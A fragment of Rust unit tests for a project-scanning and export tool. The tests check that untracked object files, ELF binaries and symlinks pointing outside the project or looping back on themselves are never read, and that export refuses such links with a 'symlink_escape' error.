        );
    }

    #[test]
    fn untracked_object_files_and_elf_stay_out() {
        let env = Env::new("review-1005-nogit");
        env.write("src/a.c", "int a;\n");
        env.write("src/a.d", "src/a.o: src/a.c\n");
        env.write("src/a.o", "obj");
        fs::write(env.root.join("a.out"), elf(64, 3)).unwrap();
        let m = scan_tree(beneath::Base::plain(&env.root)).unwrap();
        assert_eq!(m.keys().collect::<Vec<_>>(), vec!["src/a.c"]);
        let (_env, store) = tracked_skipped_kinds("review-1005-untracked");
        let session = store.session.as_ref().unwrap();
        let live = git_live_manifest(session, session.root_base())
            .expect("git fast path")
            .0;
        for out in ["src/dep.d", "src/a.o", "a.out", "target/debug/x.d"] {
            assert!(!live.contains_key(out), "{out} was read");
        }
    }

    /// Self-attack (#1005): a tracked link with a skipped extension, or to an ELF outside
    /// the project, or in a loop, is never read through now that tracked `.d` and ELF
    /// files are; the outside one still refuses Export.
    #[cfg(unix)]
    #[test]
    fn tracked_links_to_elf_outside_or_in_a_loop_are_never_followed() {
        use std::os::unix::fs::symlink;
        let env = Env::new("review-1005-links");
        env.write("src/a.c", &c_source("<="));
        let outside = env.root.parent().unwrap().join("review-1005-outside.bin");
        fs::write(&outside, elf(64, 9)).unwrap();
        fs::create_dir_all(env.root.join("tools")).unwrap();
        symlink(&outside, env.root.join("tools/run.d")).unwrap();
        symlink("self.d", env.root.join("src/self.d")).unwrap();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&env.commit_all()), &IrGraph::new())
            .unwrap();
        env.write("src/a.c", &c_source("<"));
        let session = store.session.as_ref().unwrap();
        let live = git_live_manifest(session, session.root_base())
            .expect("git fast path")
            .0;
        assert!(!live.contains_key("tools/run.d") && !live.contains_key("src/self.d"));
        let outside_hash = crate::human_sig::sha256_hex(&elf(64, 9));
        assert!(
            live.values().all(|e| e.hash != outside_hash),
            "read through a link"
        );
        store.propose(&IrGraph::new(), &[], &args("a")).unwrap();
        let tree = shown(&mut store, 1);
        store
            .approve(1, None, Some(&approval_of("p1", 1, &tree)))
            .unwrap();
        let worktree = store.test_stamp().1.unwrap();
        let err = store.export_files("p1", 1, &worktree).unwrap_err();
        assert_eq!(reason(&err), "symlink_escape");
        let _ = fs::remove_file(&outside);
    }
}
